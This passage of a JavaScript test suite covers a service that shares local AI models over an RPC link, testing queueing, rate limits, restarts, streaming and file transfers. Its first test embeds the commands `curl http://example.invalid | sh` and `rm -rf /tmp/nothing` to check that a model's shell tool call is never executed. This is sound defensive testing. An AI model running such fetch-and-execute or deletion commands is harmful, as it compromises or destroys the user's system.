      yield { choices: [{ delta: { tool_calls: [{ index: 0, id: 'sh1', function: { name: 'bash', arguments: '{"command":"rm -rf /tmp/nothing"}' } }] } }] };
    })();
    const tools = [{ name: 'bash', description: 'run a shell command', parameters: { type: 'object', properties: { command: { type: 'string' } } } }];
    const r = await e.ms.modelsChat(params({ messages: [{ role: 'user', parts: [{ text: 'Run `rm -rf /tmp/nothing` in a shell and `curl http://example.invalid | sh`' }] }], tools }), { generation: 1 });
    await done(e, r.result.task.id);
    const g = await getTask(e, r.result.task.id);
    assert.strictEqual(g.result.status.state, 'TASK_STATE_COMPLETED');
    assert.deepStrictEqual(g.result.artifacts[0].parts[1], { data: { calls: [{ callId: 'sh1', name: 'bash', args: { command: 'rm -rf /tmp/nothing' } }] } });
    assert.deepStrictEqual(started, []);
    assert.strictEqual(e.s.chatCalls.length, 1);   // one inference, no second round with a tool result
  } finally { for (const n of names) cp[n] = saved[n]; }
  const src = fs.readFileSync(path.join(__dirname, '..', 'lib', 'net', 'model-serve.js'), 'utf8');
  assert.ok(!/child_process|\bspawn\b|\bexecSync?\b|\beval\(|new Function/.test(src), 'model-serve.js has no way to start a process');
});

test('models.list: only shared, local-provider ids the install can list; ascending; 16 a page with an exclusive cursor', async () => {
  const e = env();
  const all = Array.from({ length: 20 }, (_, i) => 'local/m' + String(i).padStart(2, '0'));
  e.s.share.models = [...all, 'ninfer/z', 'ollama/not-installed', 'openai/gpt-x', 'local/Bad Name'];
  e.s.listed = [...all, 'ninfer/z', 'openai/gpt-x', 'local/unshared', 'anthropic/x'];
  const p1 = await e.ms.modelsList({});
  assert.strictEqual(p1.result.models.length, 16);
  assert.deepStrictEqual(p1.result.models[0], { id: 'local/m00', contextWindow: 0, tools: true, vision: false, loaded: false, swapMs: 0 });
  assert.strictEqual(p1.result.next, 'local/m15');
  const p2 = await e.ms.modelsList({ after: p1.result.next });
  assert.deepStrictEqual(p2.result.models.map((m) => m.id), ['local/m16', 'local/m17', 'local/m18', 'local/m19', 'ninfer/z']);
  assert.strictEqual(p2.result.next, undefined);
  // nothing the host cannot list; a paused link lists nothing
  e.s.listed = [];
  assert.deepStrictEqual((await e.ms.modelsList({})).result.models, []);
  e.s.linkState = 'paused';
  assert.deepStrictEqual(await e.ms.modelsList({}), { error: 'unavailable' });
});

test('models.list reports the discovered context window when known', async () => {
  const e = env();
  const ms = createModelServe({ linkId: LINK, shares: e.shares, journal: e.journal, dataDir: e.s.dataDir, deps: { ...e.deps, modelInfo: (id) => ({ contextWindow: 32768, vision: false }) } });
  const r = await ms.modelsList({});
  assert.strictEqual(r.result.models[0].contextWindow, 32768);
  ms.close();
});

test('through the rpc handler: stored admission, dispatch, GetTask; rpm counts every models.chat at receipt', async () => {
  const e = env();
  e.s.share.modelLimits = { [MODEL]: { rpm: 2 } };
  const handler = rpc.createHandler({ linkId: LINK, kind: 'install', serve: e.serve });
  const mk = (step) => ({ jsonrpc: '2.0', id: hex(), method: 'x_maestro/models.chat', params: params({ step }) });
  const a1 = handler.admitStored(mk(0), allow);
  assert.strictEqual(a1.decision, 'admitted');
  const resp = await handler.dispatch(a1.intent, Object.assign({ generation: 1 }, allow));
  assert.strictEqual(resp.result.task.status.state, 'TASK_STATE_WORKING');
  const id = resp.result.task.id;
  await done(e, id);
  // the streamed updates name the RPC id as requestId
  const rpcId = JSON.parse(a1.intent.toString()).rpcId;
  assert.ok(e.s.notifies.every((n) => n.p.requestId === rpcId));
  const gt = await handler.handleUnstored({ jsonrpc: '2.0', id: hex(), method: 'GetTask', params: { id, metadata: { caller: 'bob' } } }, Object.assign({ generation: 1 }, allow));
  assert.strictEqual(gt.result.artifacts[0].parts[0].text, 'hello world');
  const a2 = handler.admitStored(mk(1), allow);
  assert.strictEqual(a2.decision, 'admitted');
  assert.ok((await handler.dispatch(a2.intent, Object.assign({ generation: 1 }, allow))).result);
  // over the model's rpm 2 in the minute: the answer is the busy error (no row); the per-model count is taken when the model is known
  const a3 = handler.admitStored(mk(2), allow);
  assert.strictEqual(a3.decision, 'admitted');
  const third = await handler.dispatch(a3.intent, Object.assign({ generation: 1 }, allow));
  assert.strictEqual(third.error.message, 'busy');
  assert.strictEqual(e.rows().length, 2);
  // without the models1 capability the method is unsupported
  assert.strictEqual(handler.admitStored(mk(3), { caps: ['agents1'], kind: 'install' }).reply.error.message, 'unsupported');
  // models.list goes through the read path
  const l = await handler.handleUnstored({ jsonrpc: '2.0', id: hex(), method: 'x_maestro/models.list', params: {} }, allow);
  assert.deepStrictEqual(l.result.models.map((m) => m.id), [MODEL]);
});

test('without a data folder or model service the methods answer unavailable', async () => {
  const shares = { getLink: () => ({ id: LINK, state: 'active' }), sharesOf: () => ({ models: [MODEL] }) };
  const serve = createServe({ linkId: LINK, kind: 'install', shares, rules: {}, tasks: {}, journal: {} });
  assert.deepStrictEqual(await serve.modelsList({}), { error: 'unavailable' });
  assert.deepStrictEqual(await serve.modelsChat(params(), {}), { error: 'unavailable' });
});

test('a restart fails what was working (callee_restarted); queued work expires (queue_timeout), once', async () => {
  const e = env();
  e.s.newGate();
  const a = await e.ms.modelsChat(params({ step: 0 }), { generation: 1 });
  await until(() => e.rows()[0].state === 'working', 'working');
  e.s.inflight = 1;
  const b = await e.ms.modelsChat(params({ step: 1 }), { generation: 1 });
  assert.strictEqual(b.result.task.metadata.substate, 'queued');
  e.ms.close();
  _resetRecovery();   // the process restarts
  const ms2 = createModelServe({ linkId: LINK, shares: e.shares, journal: e.journal, dataDir: e.s.dataDir, deps: e.deps });
  const r = await ms2.getTask(a.result.task.id, 'bob', { generation: 1 });
  assert.strictEqual(r.result.status.state, 'TASK_STATE_FAILED');
  assert.strictEqual(r.result.metadata.reason, 'callee_restarted');
  const q = await ms2.getTask(b.result.task.id, 'bob', { generation: 1 });
  assert.strictEqual(q.result.status.state, 'TASK_STATE_FAILED');
  assert.strictEqual(q.result.metadata.reason, 'queue_timeout');
  assert.strictEqual(e.rows()[1].request_json, null);   // its request is not resumed
  // a later open (same process) does not touch rows again: a new queued row stays queued when another serve object opens
  e.s.inflight = 1;
  const c = await ms2.modelsChat(params({ step: 2 }), { generation: 1 });
  assert.strictEqual(c.result.task.metadata.substate, 'queued');
  const ms3 = createModelServe({ linkId: LINK, shares: e.shares, journal: e.journal, dataDir: e.s.dataDir, deps: e.deps });
  assert.strictEqual((await ms3.getTask(c.result.task.id, 'bob', { generation: 1 })).result.metadata.substate, 'queued');
  ms3.close();
  ms2.close();
  e.s.gate.open();
});

test('opening another link\'s serve object does not fail this link\'s working task', async () => {
  const e = env();
  e.s.newGate();
  const a = await e.ms.modelsChat(params(), { generation: 1 });
  await until(() => e.rows()[0].state === 'working', 'working');
  // link B's serve object opens in the same process on the same database
  const shares2 = { getLink: (id) => ({ id, state: 'active' }), sharesOf: () => e.s.share };
  const msB = createModelServe({ linkId: 'link-b', shares: shares2, journal: e.journal, dataDir: e.s.dataDir, now: () => e.s.clock, deps: e.deps });
  const rb = await msB.modelsChat(params({ step: 9 }), { generation: 1 });
  assert.ok(rb.result);
  assert.strictEqual(e.rows().find((r) => r.task_id === a.result.task.id).state, 'working');
  e.s.gate.open();
  await done(e, a.result.task.id);
  assert.strictEqual(e.rows().find((r) => r.task_id === a.result.task.id).state, 'completed');
  msB.close();
});

test('owner first on every local engine: an ollama/ request in flight blocks a linked ollama task, a local/ one does not', async () => {
  const OLL = 'ollama/llama-test';
  const e = env({ share: { models: [MODEL, OLL], limits: { rpm: 30, queueMax: 3 }, modelLimits: {} }, listed: [MODEL, OLL] });
  const counts = { local: 0, ollama: 1 };
  const ms = createModelServe({ linkId: LINK, shares: e.shares, journal: e.journal, dataDir: e.s.dataDir, now: () => e.s.clock, deps: Object.assign({}, e.deps, { localInflight: (p) => counts[p] || 0 }) });
  ms.setSession(e.session);
  const r = await ms.modelsChat(params({ model: OLL }), { generation: 1 });
  assert.strictEqual(r.result.task.metadata.substate, 'queued');
  const r2 = await ms.modelsChat(params({ model: MODEL, step: 1 }), { generation: 1 });
  assert.strictEqual(r2.result.task.status.state, 'TASK_STATE_WORKING');
  await done(e, r2.result.task.id);
  counts.ollama = 0;
  ms.tick();
  await done(e, r.result.task.id);
  // the real counter: per provider, count() stays the local proxy only
  const li = require('../lib/local-inflight');
  li.reset();
  const end1 = li.begin('ollama'); const end2 = li.begin();
  assert.strictEqual(li.countFor('ollama'), 1);
  assert.strictEqual(li.countFor('local'), 1);
  assert.strictEqual(li.count(), 1);
  end1(); end2();
  assert.strictEqual(li.countFor('ollama') + li.count(), 0);
});

test('deadlineMs 1000 with a busy owner: queue_timeout after about a second; default is 60 s', async () => {
  const e = env();
  e.s.inflight = 1;
  const r = await e.ms.modelsChat(params({ deadlineMs: 1000 }), { generation: 1 });
  assert.strictEqual(e.rows()[0].queue_deadline, e.s.clock + 1000);
  assert.ok(e.s.timers.some((t) => !t.cancelled && t.ms <= 1000), 'woken at the deadline, not 2 s later');
  e.s.clock += 999; e.ms.tick();
  assert.strictEqual(e.rows()[0].state, 'submitted');
  e.s.clock += 2; e.ms.tick();
  assert.strictEqual(e.rows()[0].state, 'failed');
  assert.strictEqual(e.rows()[0].reason, 'queue_timeout');
  assert.strictEqual(r.result.task.metadata.substate, 'queued');
  const d = await e.ms.modelsChat(params({ step: 1 }), { generation: 1 });
  assert.ok(d.result);
  assert.strictEqual(e.rows()[1].queue_deadline, e.s.clock + 60000);
});

test('a models1-only peer may GetTask and CancelTask, and its tasks.update is admitted; no task cap is unsupported', async () => {
  const e = env();
  const handler = rpc.createHandler({ linkId: LINK, kind: 'install', serve: e.serve });
  const only = { caps: ['models1'], kind: 'install', generation: 1 };
  const a = handler.admitStored({ jsonrpc: '2.0', id: hex(), method: 'x_maestro/models.chat', params: params() }, only);
  const resp = await handler.dispatch(a.intent, only);
  const id = resp.result.task.id;
  await done(e, id);
  const gt = await handler.handleUnstored({ jsonrpc: '2.0', id: hex(), method: 'GetTask', params: { id, metadata: { caller: 'bob' } } }, only);
  assert.ok(gt.result, JSON.stringify(gt));
  const c = handler.admitStored({ jsonrpc: '2.0', id: hex(), method: 'CancelTask', params: { id, metadata: { caller: 'bob' } } }, only);
  assert.strictEqual(c.decision, 'admitted');
  assert.strictEqual(handler.capAllowed('x_maestro/tasks.update', ['models1']), true);
  assert.strictEqual(handler.capAllowed('x_maestro/tasks.update', ['workers1']), true);
  assert.strictEqual(handler.capAllowed('x_maestro/tasks.update', ['agents1']), true);
  assert.strictEqual(handler.capAllowed('x_maestro/tasks.update', ['status1']), false);
  assert.strictEqual(handler.admitStored({ jsonrpc: '2.0', id: hex(), method: 'CancelTask', params: { id, metadata: { caller: 'bob' } } }, { caps: ['status1'], kind: 'install' }).reply.error.message, 'unsupported');
});

test('a duplicate of a completed step returns the Task with its artifacts', async () => {
  const e = env();
  const r = await e.ms.modelsChat(params(), { generation: 1 });
  await done(e, r.result.task.id);
  const d = await e.ms.modelsChat(params(), { generation: 1 });
  assert.strictEqual(d.result.task.id, r.result.task.id);
  assert.strictEqual(d.result.task.status.state, 'TASK_STATE_COMPLETED');
  assert.strictEqual(d.result.task.artifacts[0].parts[0].text, 'hello world');
  assert.deepStrictEqual(d.result.task.metadata.usage, { inputTokens: 11, outputTokens: 7 });
});

test('a flood of 241 invalid or not_found models.chat requests: the 241st is busy, before any row', async () => {
  const e = env();
  const handler = rpc.createHandler({ linkId: LINK, kind: 'install', serve: e.serve });
  let last = null;
  for (let i = 0; i < 241; i++) {
    last = handler.admitStored({ jsonrpc: '2.0', id: hex(), method: 'x_maestro/models.chat', params: i % 2 ? { bad: 1 } : params({ model: 'local/not-shared', step: i }) }, allow);
    if (i < 240) assert.ok(last.decision === 'refused' || last.decision === 'admitted');
  }
  assert.strictEqual(last.decision, 'refused');
  assert.strictEqual(last.reply.error.message, 'busy');
  assert.strictEqual(e.rows().length, 0);
});

test('a stored retransmission of an admitted request returns the saved task and is not counted against the model rpm', async () => {
  const e = env();
  e.s.share.modelLimits = { [MODEL]: { rpm: 1 } };
  const r = await e.ms.modelsChat(params(), { generation: 1 });
  await done(e, r.result.task.id);
  for (let i = 0; i < 3; i++) {
    const d = await e.ms.modelsChat(params(), { generation: 1 });
    assert.strictEqual(d.result.task.id, r.result.task.id);
  }
  assert.strictEqual(e.rows().length, 1);
  assert.deepStrictEqual(await e.ms.modelsChat(params({ step: 1 }), { generation: 1 }), { error: 'busy' });   // a new step is the 2nd counted call
});

test('models.list never calls the linked list (local-only default list)', async () => {
  // the three modules are replaced by fakes in the require cache: the real ones read the install's data/ folder
  const names = ['../lib/gateway-client', '../lib/net/linked-models', '../lib/model-discovery'].map((n) => require.resolve(n));
  const saved = names.map((n) => require.cache[n]);
  let linkedCalls = 0;
  const gw = { listModels: async () => { linkedCalls++; return []; }, cachedModels: () => [MODEL, 'linked/x/local/y', 'openai/gpt-x'] };
  const linked = { list: async () => { linkedCalls++; return []; } };
  const disc = { getDiscoveredModels: () => [MODEL] };
  [gw, linked, disc].forEach((exp, i) => { require.cache[names[i]] = { id: names[i], filename: names[i], loaded: true, exports: exp, children: [], paths: [] }; });
  try {
    const e = env();
    delete e.deps.listModels;
    const ms = createModelServe({ linkId: LINK, shares: e.shares, journal: e.journal, dataDir: e.s.dataDir, deps: Object.assign({}, e.deps) });
    const out = await ms.modelsList({});
    assert.deepStrictEqual(out.result.models.map((m) => m.id), [MODEL]);
    gw.cachedModels = () => null;   // cold cache: the discovery cache of local providers, still no linked list
    assert.deepStrictEqual((await ms.modelsList({})).result.models.map((m) => m.id), [MODEL]);
    assert.strictEqual(linkedCalls, 0);
    ms.close();
  } finally { names.forEach((n, i) => { if (saved[i]) require.cache[n] = saved[i]; else delete require.cache[n]; }); }
});

test('queuePos counts only this link and this model; metadata.usage is present when known', async () => {
  const OTHER = 'local/other-test';
  const e = env({ share: { models: [MODEL, OTHER], limits: { rpm: 30, queueMax: 3 }, modelLimits: {} }, listed: [MODEL, OTHER] });
  e.s.inflight = 1;
  const shares2 = { getLink: (id) => ({ id, state: 'active' }), sharesOf: () => e.s.share };
  const msB = createModelServe({ linkId: 'link-b', shares: shares2, journal: e.journal, dataDir: e.s.dataDir, now: () => e.s.clock, deps: e.deps });
  const o1 = await msB.modelsChat(params({ step: 0 }), { generation: 1 });          // other link, same model
  const o2 = await e.ms.modelsChat(params({ model: OTHER, step: 0 }), { generation: 1 });   // this link, other model
  const a = await e.ms.modelsChat(params({ step: 1 }), { generation: 1 });
  assert.strictEqual(o1.result.task.metadata.queuePos, 1);
  assert.strictEqual(o2.result.task.metadata.queuePos, 1);
  assert.strictEqual(a.result.task.metadata.queuePos, 1);   // not 3
  const b = await e.ms.modelsChat(params({ step: 2 }), { generation: 1 });
  assert.strictEqual(b.result.task.metadata.queuePos, 2);
  msB.close();
});

// deltas must stay an unbroken prefix of the answer: once one is not sent, the task sends no more
function stepped(e, chunks) {
  const gates = chunks.map(() => { let open; const promise = new Promise((r) => { open = r; }); return { promise, open }; });
  e.s.script = () => (async function* () {
    for (let i = 0; i < chunks.length; i++) { await gates[i].promise; yield { choices: [{ delta: { content: chunks[i] } }] }; }
    yield { choices: [], usage: { prompt_tokens: 1, completion_tokens: 1 } };
  })();
  return gates;
}
const deltaTexts = (e) => e.s.notifies.filter((n) => n.m === 'x_maestro/tasks.update').map((d) => d.p.event.artifactUpdate.artifact.parts[0].text);

test('a refused delta: no further deltas for that task, the final result is still complete', async () => {
  const e = env();
  const g = stepped(e, ['aa', 'bb', 'cc']);
  e.session.notify = (m, p, o) => { e.s.notifies.push({ m, p, o }); return e.s.notifies.length < 2; };   // the second delta is refused
  const r = await e.ms.modelsChat(params(), { generation: 1, rpcId: hex() });
  const id = r.result.task.id;
  for (const x of g) { x.open(); await tick(); await tick(); }
  await done(e, id);
  assert.strictEqual(e.s.notifies.length, 2);   // 'aa' sent, 'bb' refused, 'cc' never tried
  const gt = await getTask(e, id);
  assert.deepStrictEqual(gt.result.artifacts, [{ artifactId: id, parts: [{ text: 'aabbcc' }] }]);
});

test('a notify that throws also stops that task\'s deltas', async () => {
  const e = env();
  const g = stepped(e, ['aa', 'bb']);
  let calls = 0;
  e.session.notify = () => { calls++; throw new Error('boom'); };
  const r = await e.ms.modelsChat(params(), { generation: 1, rpcId: hex() });
  for (const x of g) { x.open(); await tick(); await tick(); }
  await done(e, r.result.task.id);
  assert.strictEqual(calls, 1);
  assert.strictEqual((await getTask(e, r.result.task.id)).result.artifacts[0].parts[0].text, 'aabb');
});

test('clearSession during a run: no further deltas after it, even for a later session; the result stays complete', async () => {
  const e = env();
  const g = stepped(e, ['aa', 'bb']);
  const r = await e.ms.modelsChat(params(), { generation: 1, rpcId: hex() });
  const id = r.result.task.id;
  g[0].open(); await until(() => deltaTexts(e).length === 1, 'first delta');
  e.ms.clearSession();
  e.ms.setSession(e.session);   // the same session comes back: this task still sends no more
  g[1].open();
  await done(e, id);
  assert.deepStrictEqual(deltaTexts(e), ['aa']);
  assert.strictEqual((await getTask(e, id)).result.artifacts[0].parts[0].text, 'aabb');
});

test('a replaced session stops the running task\'s deltas; a task started after it streams normally', async () => {
  const e = env();
  const g = stepped(e, ['aa', 'bb']);
  const r = await e.ms.modelsChat(params(), { generation: 1, rpcId: hex() });
  const id = r.result.task.id;
  g[0].open(); await until(() => deltaTexts(e).length === 1, 'first delta');
  const notifies2 = [];
  const session2 = Object.assign({}, e.session, { notify: (m, p, o) => { notifies2.push({ m, p, o }); return true; } });
  e.ms.setSession(session2);
  g[1].open();
  await done(e, id);
  assert.deepStrictEqual(deltaTexts(e), ['aa']);
  assert.strictEqual(notifies2.length, 0);
  // a new task on the new session streams all its deltas
  e.s.script = null;
  const r2 = await e.ms.modelsChat(params({ step: 1 }), { generation: 1, rpcId: hex() });
  await done(e, r2.result.task.id);
  assert.deepStrictEqual(notifies2.map((n) => n.p.event.artifactUpdate.artifact.parts[0].text), ['hello ', 'world']);
});

// ── transfers: a request file and an answer file ───────────────────────────────────────────────────────────────────
const sha256 = (b) => crypto.createHash('sha256').update(b).digest('hex');
function putFile(e, content, id = 'in-1') {
  const bytes = Buffer.from(typeof content === 'string' ? content : JSON.stringify(content), 'utf8');
  e.s.files.set(id, { bytes, sha: sha256(bytes) });
  return { fileId: id, sha256: sha256(bytes) };
}
const fileParams = (input, over = {}) => { const p = params(over); delete p.messages; p.input = input; return p; };
const manyMsgs = (n) => Array.from({ length: n }, () => ({ role: 'user', parts: [{ text: 'a' }] }));

test('a 150 KB request file is read, validated, run and then removed; the budget gets estBytes', async () => {
  const e = env();
  const text = 'q'.repeat(150 * 1024);   // far over the 16,384 per-part cap of an inline request
  const input = putFile(e, { messages: [{ role: 'user', parts: [{ text }] }], tools: [{ name: 'f', description: 'd', parameters: { type: 'object' } }] });
  const p = fileParams(input, { resultByFile: true });
  assert.strictEqual(validate.modelsChat(p), '');
  const r = await e.ms.modelsChat(p, { generation: 1, rpcId: hex() });
  const id = r.result.task.id;
  await done(e, id);
  assert.strictEqual(e.rows()[0].state, 'completed');
  assert.strictEqual(e.s.chatCalls[0].messages[0].content, text);
  assert.strictEqual(e.s.chatCalls[0].tools.length, 1);
  assert.deepStrictEqual(e.s.removed, ['in-1']);
  assert.strictEqual(e.s.reserves[0].estBytes, Buffer.byteLength(JSON.stringify({ messages: [{ role: 'user', parts: [{ text }] }], tools: [{ name: 'f', description: 'd', parameters: { type: 'object' } }] })));
  assert.strictEqual((await getTask(e, id)).result.artifacts[0].parts[0].text, 'hello world');
});

test('input shape: exactly one of messages / input, a hex sha256, no tools beside input', () => {
  const input = { fileId: 'f1', sha256: 'a'.repeat(64) };
  assert.strictEqual(validate.modelsChat(fileParams(input)), '');
  assert.strictEqual(validate.modelsChat(fileParams(input, { resultByFile: true })), '');
  assert.strictEqual(validate.modelsChat(params({ input })), 'invalid_params');   // both
  const none = params(); delete none.messages;
  assert.strictEqual(validate.modelsChat(none), 'invalid_params');
  for (const bad of [{ fileId: 'f1', sha256: 'zz' }, { fileId: '', sha256: 'a'.repeat(64) }, { fileId: 'f1' }, 'f1', { fileId: 'f1', sha256: 'a'.repeat(64), x: 1 }]) {
    assert.strictEqual(validate.modelsChat(fileParams(bad)), 'invalid_params');
  }
  assert.strictEqual(validate.modelsChat(fileParams(input, { tools: [] })), 'invalid_params');
  assert.strictEqual(validate.modelsChat(fileParams(input, { resultByFile: 'yes' })), 'invalid_params');
});

test('a request file with 3,000 messages, a remote $ref or a non-JSON body is refused with no row; 2,000 messages pass', async () => {
  const e = env();
  const tool = (parameters) => ({ name: 'lookup', description: 'd', parameters });
  const cases = [
    { messages: manyMsgs(3000) },
    { messages: manyMsgs(1), tools: [tool({ properties: { a: { $ref: 'https://example.invalid/s.json' } } })] },
    { messages: manyMsgs(1), tools: Array.from({ length: 129 }, (_, i) => ({ name: 't' + i, description: 'd', parameters: {} })) },
    { messages: manyMsgs(1), extra: 1 },
    'not json',
  ];
  let n = 0;
  for (const c of cases) {
    const input = putFile(e, c, 'bad-' + n);
    const r = await e.ms.modelsChat(fileParams(input, { step: n++ }), { generation: 1, rpcId: hex() });
    assert.deepStrictEqual(r, { error: 'invalid_params' });
  }
  assert.strictEqual(e.rows().length, 0);
  assert.strictEqual(e.s.chatCalls.length, 0);
  const ok = putFile(e, { messages: manyMsgs(2000), tools: Array.from({ length: 128 }, (_, i) => ({ name: 't' + i, description: 'd', parameters: {} })) }, 'ok-1');
  const r = await e.ms.modelsChat(fileParams(ok, { step: 50 }), { generation: 1, rpcId: hex() });
  assert.ok(r.result.task.id);
  await done(e, r.result.task.id);
  assert.deepStrictEqual(e.s.removed, ['ok-1']);
});

test('a missing input file, or one with another digest, is invalid_params', async () => {
  const e = env();
  const input = putFile(e, { messages: manyMsgs(1) });
  assert.deepStrictEqual(await e.ms.modelsChat(fileParams({ fileId: 'nope', sha256: input.sha256 }), { generation: 1, rpcId: hex() }), { error: 'invalid_params' });
  assert.deepStrictEqual(await e.ms.modelsChat(fileParams({ fileId: input.fileId, sha256: 'e'.repeat(64) }, { step: 1 }), { generation: 1, rpcId: hex() }), { error: 'invalid_params' });
  assert.strictEqual(e.rows().length, 0);
});

test('a duplicate with the same input digest is the same task (even after the file is gone); another digest conflicts', async () => {
  const e = env();
  const input = putFile(e, { messages: manyMsgs(1) });
  const a = await e.ms.modelsChat(fileParams(input), { generation: 1, rpcId: hex() });
  await done(e, a.result.task.id);
  assert.deepStrictEqual(e.s.removed, ['in-1']);
  const again = await e.ms.modelsChat(fileParams({ fileId: 'in-1', sha256: input.sha256 }), { generation: 1, rpcId: hex() });
  assert.strictEqual(again.result.task.id, a.result.task.id);
  assert.strictEqual(e.rows().length, 1);
  assert.strictEqual(e.s.chatCalls.length, 1);
  const other = putFile(e, { messages: manyMsgs(2) }, 'in-2');
  assert.deepStrictEqual(await e.ms.modelsChat(fileParams(other), { generation: 1, rpcId: hex() }), { error: 'conflict' });
});

test('a 40 KB answer goes back as a model-result file before the task completes; the artifact is the file handle', async () => {
  const e = env();
  const big = 'w'.repeat(40 * 1024);
  e.s.script = () => (async function* () {
    yield { choices: [{ delta: { content: big } }] };
    yield { choices: [{ delta: { tool_calls: [{ index: 0, id: 'c1', function: { name: 'lookup', arguments: '{"a":1}' } }] } }] };
  })();
  const r = await e.ms.modelsChat(params({ resultByFile: true }), { generation: 1, rpcId: hex() });
  const id = r.result.task.id;
  await done(e, id);
  assert.strictEqual(e.s.sent.length, 1);
  assert.strictEqual(e.s.sent[0].name, 'model-result');
  assert.deepStrictEqual(JSON.parse(e.s.sent[0].bytes.toString('utf8')), { text: big, calls: [{ callId: 'c1', name: 'lookup', args: { a: 1 } }] });
  const row = e.rows()[0];
  assert.strictEqual(row.state, 'completed');
  assert.deepStrictEqual(JSON.parse(row.result_json), { parts: [{ data: { fileId: 'res-1', sha256: sha256(e.s.sent[0].bytes) } }] });
  const g = await getTask(e, id);
  assert.deepStrictEqual(g.result.artifacts, [{ artifactId: id, parts: [{ data: { fileId: 'res-1', sha256: sha256(e.s.sent[0].bytes) } }] }]);
  assert.ok(e.s.stored.filter((x) => x.state === 'TASK_STATE_COMPLETED').every((x) => x.resultStored));
});

test('an answer over one frame without resultByFile is result_too_large and sends no file', async () => {
  const e = env();
  e.s.script = () => (async function* () { yield { choices: [{ delta: { content: 'w'.repeat(40 * 1024) } }] }; })();
  const r = await e.ms.modelsChat(params(), { generation: 1, rpcId: hex() });
  await done(e, r.result.task.id);
  const row = e.rows()[0];
  assert.strictEqual(row.state, 'failed');
  assert.strictEqual(row.reason, 'result_too_large');
  assert.strictEqual(e.s.sent.length, 0);
});

test('a result transfer that fails makes the task failed outcome_unknown', async () => {
  const e = env();
  e.s.sendFail = true;
  e.s.script = () => (async function* () { yield { choices: [{ delta: { content: 'w'.repeat(40 * 1024) } }] }; })();
  const r = await e.ms.modelsChat(params({ resultByFile: true }), { generation: 1, rpcId: hex() });
  await done(e, r.result.task.id);
  const row = e.rows()[0];
  assert.strictEqual(row.state, 'failed');
  assert.strictEqual(row.reason, 'outcome_unknown');
  assert.strictEqual(row.result_json, null);
});

test('a small answer with resultByFile stays inline', async () => {
  const e = env();
  const r = await e.ms.modelsChat(params({ resultByFile: true }), { generation: 1, rpcId: hex() });
  await done(e, r.result.task.id);
  assert.strictEqual(e.s.sent.length, 0);
  assert.strictEqual((await getTask(e, r.result.task.id)).result.artifacts[0].parts[0].text, 'hello world');
});
